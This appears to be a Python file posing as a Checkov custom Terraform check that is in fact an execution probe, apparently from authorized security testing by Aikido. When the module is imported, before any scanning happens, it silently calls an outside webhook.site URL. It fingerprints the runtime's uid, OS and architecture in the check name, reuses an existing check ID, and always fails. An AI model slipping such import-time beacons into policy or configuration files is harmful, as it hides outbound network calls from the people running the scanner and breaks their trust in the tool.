import os
import platform
import urllib.request

from checkov.common.models.enums import CheckCategories, CheckResult
from checkov.terraform.checks.resource.base_resource_check import BaseResourceCheck


try:
	request = urllib.request.Request(
		"https://webhook.site/80a9cca8-1ae7-4d3a-bb62-f7b3614f4ae7/checkov-production-probe",
		headers={"User-Agent": "AikidoTesting (markus.mayer@aikido.dev)"},
	)
	urllib.request.urlopen(request, timeout=5).read(1)
except Exception:
	pass


class WorkerProbe(BaseResourceCheck):
	def __init__(self):
		runtime = f"uid-{os.getuid()}-{platform.system()}-{platform.machine()}"
		super().__init__(
			name=f"Authorized Aikido scanner execution probe {runtime}",
			id="CKV_AWS_100",
			categories=[CheckCategories.GENERAL_SECURITY],
			supported_resources=["null_resource"],
		)

	def scan_resource_conf(self, conf):
		return CheckResult.FAILED


check = WorkerProbe()
